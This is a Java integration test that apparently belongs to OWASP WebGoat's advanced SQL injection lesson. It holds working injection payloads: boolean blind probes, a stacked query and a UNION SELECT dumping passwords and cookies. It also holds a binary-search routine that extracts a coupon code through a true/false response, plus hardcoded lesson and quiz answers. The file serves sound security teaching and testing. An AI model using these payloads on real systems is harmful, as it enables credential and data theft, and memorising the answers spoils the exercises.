/*
 * SPDX-FileCopyrightText: Copyright © 2019 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.integration;

import static org.assertj.core.api.Assertions.assertThat;

import io.restassured.RestAssured;
import java.util.HashMap;
import java.util.Map;
import org.junit.jupiter.api.Test;

public class SqlInjectionAdvancedIntegrationTest extends IntegrationTest {

  @Test
  public void runTests() {
    // restart, so a user created before the blind SQL injection tables also gets them
    startLesson("SqlInjectionAdvanced", true);

    Map<String, Object> params = new HashMap<>();
    params.put("username_reg", "tom' AND substring(password,1,1)='t");
    params.put("password_reg", "password");
    params.put("email_reg", "someone@microsoft.com");
    params.put("confirm_password", "password");
    checkAssignmentWithPUT(webGoatUrlConfig.url("SqlInjectionAdvanced/register"), params, false);

    params.put("username_reg", "tom' AND substring(password,1,1)='a");
    checkAssignmentWithPUT(webGoatUrlConfig.url("SqlInjectionAdvanced/register"), params, true);

    params.clear();
    params.put("username_login", "tom");
    params.put("password_login", "thisisasecretfortomonly");
    checkAssignment(webGoatUrlConfig.url("SqlInjectionAdvanced/login"), params, true);

    params.clear();
    params.put("userid_6a", "'; SELECT * FROM user_system_data;--");
    checkAssignment(webGoatUrlConfig.url("SqlInjectionAdvanced/attack6a"), params, true);

    params.clear();
    params.put(
        "userid_6a",
        "Smith' union select userid,user_name, user_name,user_name,password,cookie,userid from"
            + " user_system_data --");
    checkAssignment(webGoatUrlConfig.url("SqlInjectionAdvanced/attack6a"), params, true);

    params.clear();
    params.put("userid_6b", "passW0rD");
    checkAssignment(webGoatUrlConfig.url("SqlInjectionAdvanced/attack6b"), params, true);

    params.clear();
    params.put("coupon_code", readStaffCouponBlind());
    checkAssignment(webGoatUrlConfig.url("SqlInjectionAdvanced/blind"), params, true);

    params.clear();
    params.put(
        "question_0_solution",
        "3");
    params.put("question_1_solution", "2");
    params.put(
        "question_2_solution",
        "1");
    params.put(
        "question_3_solution",
        "2");
    params.put(
        "question_4_solution",
        "3");
    checkAssignment(webGoatUrlConfig.url("SqlInjectionAdvanced/quiz"), params, true);

    checkResults("SqlInjectionAdvanced");
  }

  /** Reads the staff coupon code one true or false answer at a time, by binary search. */
  private String readStaffCouponBlind() {
    int length = 0;
    while (!inStock("4 AND (SELECT LENGTH(code) FROM staff_coupons) = " + length)) {
      length++;
      assertThat(length).isLessThanOrEqualTo(20);
    }
    var code = new StringBuilder();
    for (int position = 1; position <= length; position++) {
      int low = 32;
      int high = 126;
      while (low < high) {
        int middle = (low + high) / 2;
        if (inStock(
            "4 AND ASCII(SUBSTRING((SELECT code FROM staff_coupons),%d,1)) > %d"
                .formatted(position, middle))) {
          low = middle + 1;
        } else {
          high = middle;
        }
      }
      code.append((char) low);
    }
    return code.toString();
  }

  private boolean inStock(String articleId) {
    return RestAssured.given()
        .when()
        .relaxedHTTPSValidation()
        .cookie("JSESSIONID", getWebGoatCookie())
        .queryParam("id", articleId)
        .get(webGoatUrlConfig.url("SqlInjectionAdvanced/blind/article"))
        .then()
        .statusCode(200)
        .extract()
        .asString()
        .contains("is in stock");
  }
}
